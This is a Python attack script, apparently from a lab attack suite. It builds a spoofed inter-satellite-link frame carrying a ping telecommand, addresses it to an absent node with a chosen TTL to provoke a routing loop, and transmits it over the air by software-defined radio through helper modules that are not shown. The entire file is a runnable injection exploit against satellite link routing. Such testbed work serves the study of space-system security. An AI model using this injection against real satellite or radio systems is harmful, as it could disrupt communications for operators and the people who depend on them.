#!/usr/bin/env python3
"""Attack 21 over the air: inject the absent-node frame by SDR.

Builds the identical frame as 21_isl_ttl_loop_usb.py. Radio transmit is
lab-specific -- see _isl_rf.transmit().
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from _isl_lib import build_isl_frame, build_spp_tc, ISL_NODE_SAT_A, APID_TC_PING  # noqa: E402
import _isl_rf  # noqa: E402


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--dst", default="0x0C")
    ap.add_argument("--ttl", type=int, default=15)
    args = ap.parse_args()

    spp = build_spp_tc(APID_TC_PING, b"")
    frame = build_isl_frame(src=ISL_NODE_SAT_A, dst=int(args.dst, 0),
                            ttl=args.ttl, counter=0x21, flags=0,
                            hops=[ISL_NODE_SAT_A], spp=spp)
    _isl_rf.transmit(frame)
    print(f"[+] transmitted frame for absent {args.dst}, ttl {args.ttl}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
